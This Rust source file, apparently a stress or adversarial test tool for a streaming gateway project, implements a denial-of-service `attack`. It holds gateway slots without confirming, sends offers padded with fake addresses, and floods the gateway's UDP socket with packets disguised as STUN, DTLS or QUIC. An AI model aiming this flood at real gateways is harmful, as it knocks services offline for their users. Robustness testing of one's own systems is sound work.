// SPDX-License-Identifier: AGPL-3.0-only

//! Many browsers at once that want everything a gateway has.

use std::time::Duration;

use galtcli::browsers::client::{Browser, Talk};
use galtcli::browsers::rtc::Identity;
use galtcli::relays::Relays;
use galtcore::browser::{Ask, Gateway, Reply, Up, WebLink};
use galtcore::id::Track;
use galtcore::random::Random;
use tokio::net::UdpSocket;
use tokio::task::LocalSet;
use tokio::time::{MissedTickBehavior, interval, sleep};

/// Attacks the first gateway of the link until it is stopped. All of these have new keys each time.
pub async fn attack(target: WebLink, relays: Relays) -> anyhow::Result<()> {
    const EACH: usize = 6;

    let track = Track {
        channel: target.channel,
        broadcast: target.broadcast,
        track: 0,
    };
    let Some(gateway) = target.gateways.first().copied() else {
        anyhow::bail!("no gateway in the link");
    };
    let attackers = LocalSet::new();
    for _ in 0..EACH {
        let of_greedy = relays.clone();
        attackers.spawn_local(async move {
            loop {
                let _ = take_and_never_confirm(&of_greedy, gateway, track).await;
                sleep(Duration::from_millis(100)).await;
            }
        });
        let of_absent = relays.clone();
        attackers.spawn_local(async move {
            loop {
                let _ = offer_and_stay_away(&of_absent, gateway).await;
                sleep(Duration::from_millis(100)).await;
            }
        });
    }
    attackers.spawn_local(async move {
        loop {
            let _ = flood(&relays, gateway, track).await;
            sleep(Duration::from_secs(1)).await;
        }
    });
    attackers.await;
    Ok(())
}

async fn take_and_never_confirm(
    relays: &Relays,
    gateway: Gateway,
    track: Track,
) -> anyhow::Result<()> {
    let mut browser = Browser::connect(relays, gateway, track).await?;
    browser.say(Up::Start(Some((0, 0))))?;
    browser.count(Duration::from_secs(30)).await?;
    Ok(())
}

async fn offer_and_stay_away(relays: &Relays, gateway: Gateway) -> anyhow::Result<()> {
    let mut talk = Talk::begin(relays, gateway).await?;
    let offer = Identity::generate()?.describe(&[7; 32]);
    talk.ask(Ask::Offer(offer)).await?;
    // It would like more addresses than there are.
    for port in 1..=100 {
        talk.tell(Ask::Addr(([198, 18, 0, 9], port).into())).await?;
    }
    Ok(())
}

/// Sends the gateway's socket as many packets as fit through 10 Mbit/s. Each looks like the start of something.
async fn flood(relays: &Relays, gateway: Gateway, track: Track) -> anyhow::Result<()> {
    const PACKETS_PER_MS: usize = 10;

    let mut talk = Talk::begin(relays, gateway).await?;
    talk.has_slot(track).await?;
    let offer = Identity::generate()?.describe(&[8; 32]);
    let Reply::Answer(answer) = talk.ask(Ask::Offer(offer)).await? else {
        anyhow::bail!("turned away");
    };
    let socket = UdpSocket::bind("0.0.0.0:0").await?;
    let mut random = Random(1);
    let mut ticks = interval(Duration::from_millis(1));
    ticks.set_missed_tick_behavior(MissedTickBehavior::Skip);
    loop {
        ticks.tick().await;
        for _ in 0..PACKETS_PER_MS {
            let mut packet: Vec<u8> = (0..10).flat_map(|_| random.bits().to_be_bytes()).collect();
            // STUN with its cookie, DTLS, or either kind of QUIC.
            packet[0] = [0, 22, 0x45, 0xc3][random.below(4) as usize];
            if packet[0] == 0 {
                packet[1..8].copy_from_slice(&[1, 0, 60, 0x21, 0x12, 0xa4, 0x42]);
            }
            for addr in &answer.addrs {
                let _ = socket.send_to(&packet, addr).await;
            }
        }
    }
}
